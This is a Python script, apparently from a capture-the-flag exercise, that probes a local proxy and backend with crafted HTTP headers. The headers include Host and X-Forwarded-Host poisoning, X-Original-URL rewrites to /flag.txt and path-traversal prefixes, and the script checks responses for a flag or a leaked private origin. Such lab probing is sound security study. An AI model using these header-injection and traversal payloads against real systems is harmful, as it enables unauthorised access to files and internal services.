#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import json
import socket
import time
from pathlib import Path


ROOT = Path(__file__).resolve().parent
MARK = "codex-origin-probe.invalid"


def request(port: int, target: str, headers: dict[str, str]) -> dict[str, object]:
    h = {"Host": "localhost", "Accept": "text/html,application/json,*/*", "Connection": "close"}
    h.update(headers)
    raw = f"GET {target} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in h.items()) + "\r\n"
    with socket.create_connection(("127.0.0.1", port), timeout=5) as s:
        s.settimeout(5)
        s.sendall(raw.encode("latin1"))
        data = b""
        while b"\r\n\r\n" not in data:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
        if b"\r\n\r\n" in data:
            head, body = data.split(b"\r\n\r\n", 1)
        else:
            head, body = data, b""
        headers_out = {}
        for line in head.split(b"\r\n")[1:]:
            if b":" in line:
                k, v = line.split(b":", 1)
                headers_out[k.decode("latin1").lower()] = v.strip().decode("latin1")
        n = int(headers_out.get("content-length", "0") or "0")
        while len(body) < n:
            chunk = s.recv(65536)
            if not chunk:
                break
            body += chunk
    status_line = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    parts = status_line.split(" ", 2)
    body = body[:n]
    text = body.decode("utf-8", "replace")
    return {
        "status": int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0,
        "headers": headers_out,
        "sha256": hashlib.sha256(body).hexdigest(),
        "body_len": len(body),
        "prefix": text[:300],
        "contains_mark": MARK in text or MARK in json.dumps(headers_out),
        "contains_flagish": "r3ctf{" in text or "R3CTF{" in text,
        "private_origin": "127.0.0.1:15081" in text or "127.0.0.1:15081" in json.dumps(headers_out),
    }


def wait_ready() -> None:
    deadline = time.time() + 20
    while time.time() < deadline:
        try:
            if request(8080, "/healthz", {})["status"] == 200:
                return
        except Exception:
            pass
        time.sleep(0.4)
    raise SystemExit("not ready")


def main() -> None:
    wait_ready()
    cases = {
        "host": {"Host": MARK},
        "host_with_port": {"Host": MARK + ":31337"},
        "x_forwarded_host": {"X-Forwarded-Host": MARK},
        "x_forwarded_server": {"X-Forwarded-Server": MARK},
        "forwarded_host": {"Forwarded": f"for=1.2.3.4;host={MARK};proto=https"},
        "x_original_url_flag": {"X-Original-URL": "/flag.txt"},
        "x_rewrite_url_flag": {"X-Rewrite-URL": "/flag.txt"},
        "x_forwarded_prefix_static": {"X-Forwarded-Prefix": "/static/../../../../"},
        "x_script_name_static": {"X-Script-Name": "/static/../../../../"},
        "combo": {
            "Host": MARK,
            "X-Forwarded-Host": MARK,
            "Forwarded": f"for=1.2.3.4;host={MARK};proto=https",
            "X-Original-URL": "/flag.txt",
            "X-Rewrite-URL": "/flag.txt",
            "X-Forwarded-Prefix": "/codex",
        },
    }
    targets = ["/", "/status", "/api/status", "/static//app.css"]
    rows = []
    for name, headers in cases.items():
        for target in targets:
            rows.append({
                "case": name,
                "target": target,
                "headers": headers,
                "proxy": request(8080, target, headers),
                "backend": request(15081, target, headers),
            })
    out = {"mark": MARK, "rows": rows, "generated_at": int(time.time())}
    (ROOT / "header_origin_results.json").write_text(json.dumps(out, indent=2, sort_keys=True))
    print(json.dumps(out, indent=2, sort_keys=True))


if __name__ == "__main__":
    main()
